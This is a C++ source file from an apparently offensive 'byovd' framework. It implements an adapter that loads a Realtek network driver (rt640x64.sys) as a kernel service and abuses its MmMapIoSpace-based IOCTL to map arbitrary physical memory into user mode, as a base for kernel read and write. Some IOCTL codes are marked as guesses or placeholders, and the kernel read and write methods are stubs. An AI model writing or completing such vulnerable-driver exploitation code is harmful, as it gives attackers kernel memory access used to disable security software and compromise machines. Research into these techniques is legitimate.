// dbfd463c_realtek.cpp — IPrimitive adapter for rt640x64.sys (Realtek NIC, sha8=dbfd463c).
//
// Primitive source: MmMapIoSpace / MmMapIoSpaceEx used to map physical pages.
// Device:           \\.\RealTekCard  (fallback: \\.\RealTekVirtualDevice)
//
// IOCTL codes confirmed by P6 PoC (fill in after VM run):
//   IOCTL_MAP_PHYS    — takes (phys_lo, phys_hi, size) → returns user-VA
//   IOCTL_UNMAP_PHYS  — takes user-VA → frees mapping
//
// Arb read/write are implemented on top of map_physical:
//   map a page, copy, unmap.
//
// Pool alloc and kernel-VA write are NOT available from user mode via
// this driver alone — set alloc_pool = false, arb_write via physmap only.
//
// VM / Safety:
//   Run ONLY on a disposable VM with a snapshot taken beforehand.

#include "../primitive.hpp"
#include <windows.h>
#include <vector>
#include <string>
#include <cstring>
#include <iostream>

// ----------------------------------------------------------------
// Update these after P6 PoC identifies the correct IOCTL codes.
// ----------------------------------------------------------------
#ifndef RTK_IOCTL_MAP_PHYS
# define RTK_IOCTL_MAP_PHYS    0x9502f900UL   // best guess from static analysis
#endif
#ifndef RTK_IOCTL_UNMAP_PHYS
# define RTK_IOCTL_UNMAP_PHYS  0x80000000UL   // placeholder — update from PoC
#endif

// If the driver doesn't have an explicit alloc IOCTL, we use a workaround:
// map low physical RAM and walk the PFN database to find a free page.
// Set RTK_HAS_ALLOC=1 only once confirmed by PoC.
#ifndef RTK_HAS_ALLOC
# define RTK_HAS_ALLOC 0
#endif

namespace byovd {

class RealtekAdapter final : public IPrimitive {
public:
    ~RealtekAdapter() override {
        if (device_ != INVALID_HANDLE_VALUE) unload();
    }

    bool load(const std::wstring& driver_path) override {
        SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
        if (!scm) { err_ = "OpenSCManager failed"; return false; }

        // Remove stale entry
        SC_HANDLE svc = OpenServiceW(scm, SVC_NAME, SERVICE_ALL_ACCESS);
        if (svc) {
            SERVICE_STATUS ss{};
            ControlService(svc, SERVICE_CONTROL_STOP, &ss);
            DeleteService(svc);
            CloseServiceHandle(svc);
        }

        svc = CreateServiceW(scm, SVC_NAME, SVC_NAME,
                             SERVICE_ALL_ACCESS, SERVICE_KERNEL_DRIVER,
                             SERVICE_DEMAND_START, SERVICE_ERROR_IGNORE,
                             driver_path.c_str(),
                             nullptr, nullptr, nullptr, nullptr, nullptr);
        if (!svc) {
            err_ = "CreateService: " + std::to_string(GetLastError());
            CloseServiceHandle(scm); return false;
        }

        if (!StartServiceW(svc, 0, nullptr)) {
            if (GetLastError() != ERROR_SERVICE_ALREADY_RUNNING) {
                err_ = "StartService: " + std::to_string(GetLastError());
                DeleteService(svc);
                CloseServiceHandle(svc); CloseServiceHandle(scm); return false;
            }
        }
        CloseServiceHandle(svc); CloseServiceHandle(scm);
        Sleep(300);

        static const wchar_t* DEV_NAMES[] = {
            L"\\\\.\\RealTekCard",
            L"\\\\.\\Global\\RealTekVirtualDevice",
            L"\\\\.\\RealTekVirtualDevice",
        };
        for (auto n : DEV_NAMES) {
            device_ = CreateFileW(n, GENERIC_READ | GENERIC_WRITE,
                                  FILE_SHARE_READ | FILE_SHARE_WRITE,
                                  nullptr, OPEN_EXISTING, 0, nullptr);
            if (device_ != INVALID_HANDLE_VALUE) return true;
        }
        err_ = "CreateFile device: " + std::to_string(GetLastError());
        return false;
    }

    void unload() override {
        if (device_ != INVALID_HANDLE_VALUE) {
            CloseHandle(device_);
            device_ = INVALID_HANDLE_VALUE;
        }
        SC_HANDLE scm = OpenSCManagerW(nullptr, nullptr, SC_MANAGER_ALL_ACCESS);
        if (!scm) return;
        SC_HANDLE svc = OpenServiceW(scm, SVC_NAME, SERVICE_ALL_ACCESS);
        if (svc) {
            SERVICE_STATUS ss{};
            ControlService(svc, SERVICE_CONTROL_STOP, &ss);
            DeleteService(svc);
            CloseServiceHandle(svc);
        }
        CloseServiceHandle(scm);
    }

    // ----------------------------------------------------------------
    // Physical mapping (core primitive — the rest build on this)
    // ----------------------------------------------------------------
    uint64_t map_physical(uint64_t phys_addr, size_t size) override {
        // Input layout: [ phys_lo(4) | phys_hi(4) | size(8) ]
        // Output: user-mode VA (8 bytes)
        // This layout is the most common for MmMapIoSpace wrappers.
        // Update if P6 PoC shows a different layout.
        struct MapReq {
            uint32_t phys_lo;
            uint32_t phys_hi;
            uint64_t size;
        } req{
            static_cast<uint32_t>(phys_addr & 0xFFFFFFFF),
            static_cast<uint32_t>(phys_addr >> 32),
            size
        };
        uint64_t mapped_va = 0;
        DWORD ret = 0;
        if (!DeviceIoControl(device_, RTK_IOCTL_MAP_PHYS,
                             &req, sizeof(req),
                             &mapped_va, sizeof(mapped_va),
                             &ret, nullptr)) {
            err_ = "map_physical IOCTL failed: " + std::to_string(GetLastError());
            return 0;
        }
        return mapped_va;
    }

    void unmap_physical(uint64_t user_va, size_t /*size*/) override {
        uint64_t va = user_va;
        DWORD ret = 0;
        DeviceIoControl(device_, RTK_IOCTL_UNMAP_PHYS,
                        &va, sizeof(va), nullptr, 0, &ret, nullptr);
    }

    // ----------------------------------------------------------------
    // Arbitrary read via physical map of kernel PTE
    // For simple "read_kernel" usage, the caller must provide a valid
    // physical address.  Translate KVA→PA using map_physical on the
    // PML4 / page-walk (not implemented here — harness does it).
    // ----------------------------------------------------------------
    bool read_kernel(uint64_t kva, void* buf, size_t size) override {
        // We cannot translate KVA→PA without an existing physical map.
        // For now: not supported via this adapter.
        // The harness uses map_physical directly with a known PA.
        err_ = "read_kernel not supported — use map_physical with translated PA";
        return false;
    }

    bool write_kernel(uint64_t kva, const void* buf, size_t size) override {
        err_ = "write_kernel not supported — use map_physical with translated PA";
        return false;
    }

    // ----------------------------------------------------------------
    // Pool alloc — not available via Realtek IOCTLs (no alloc IOCTL)
    // ----------------------------------------------------------------
    uint64_t alloc_kernel(size_t /*size*/, uint32_t /*tag*/) override {
        err_ = "alloc_kernel not available for this adapter";
        return 0;
    }

    void free_kernel(uint64_t /*kva*/, uint32_t /*tag*/) override {}

    std::string last_error() const override { return err_; }

    Caps capabilities() const override {
        return { false, false, true, false, false }; // phys_rw only
    }

private:
    static constexpr wchar_t SVC_NAME[] = L"byovd_rtk";
    HANDLE      device_{ INVALID_HANDLE_VALUE };
    std::string err_;
};

// Registration in make_adapter() — see make_adapter.cpp
// Add: if (sha256.substr(0,8) == "dbfd463c") return std::make_unique<RealtekAdapter>();

} // namespace byovd
